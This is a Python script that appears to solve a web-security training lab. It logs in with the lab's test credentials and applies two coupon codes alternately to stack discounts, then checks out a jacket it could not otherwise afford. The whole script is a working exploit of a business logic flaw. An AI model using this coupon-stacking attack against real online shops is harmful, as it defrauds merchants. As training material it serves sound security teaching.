import requests
import sys
import urllib3
import urllib
from bs4 import BeautifulSoup
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}

def get_csrf_token(s,url):
	r=s.get(url+'/login',verify=False,proxies=proxies)
	soup=BeautifulSoup(r.text,'html.parser')
	csrf=soup.find("input")['value']
	return csrf

def business_logic_flaw(s,url):
	csrf=get_csrf_token(s,url)
	data={'csrf':csrf,'username':'wiener','password':'peter'}
	r=s.post(url+'/login',data=data,verify=False,proxies=proxies)
	if "Log out" in r.text:
		data={'productId':'1','redir':'PRODUCT','quantity':'1'}
		r=s.post(url+'/cart',data=data,verify=False,proxies=proxies)
		csrf=get_csrf_token(s,url)
		for i in range(0,9):
			if i % 2 == 1:
				data={'csrf':csrf,'coupon':'NEWCUST5'}
				res=s.post(url+'/cart/coupon',data=data,verify=False,proxies=proxies)
				csrf=get_csrf_token(s,url)
			else:
				data={'csrf':csrf,'coupon':'SIGNUP30'}
				res=s.post(url+'/cart/coupon',data=data,verify=False,proxies=proxies)
				csrf=get_csrf_token(s,url)
		data={'csrf':csrf}
		response=s.post(url+'/cart/checkout',data=data,verify=False,proxies=proxies)
		if "Your order is on its way" in response.text:
			print("[+] Congratulations ordered Lightweight l33t Leather Jacket successfully")
		else:
			print("[-] Login was not successful")
			sys.exit(-1)
	else:
		print("[-] Failed login was not successful")
		sys.exit(-1)

if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[-] Usage python3 {sys.argv} https://vlunerablewebsite.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	s=requests.Session()
	business_logic_flaw(s,url)

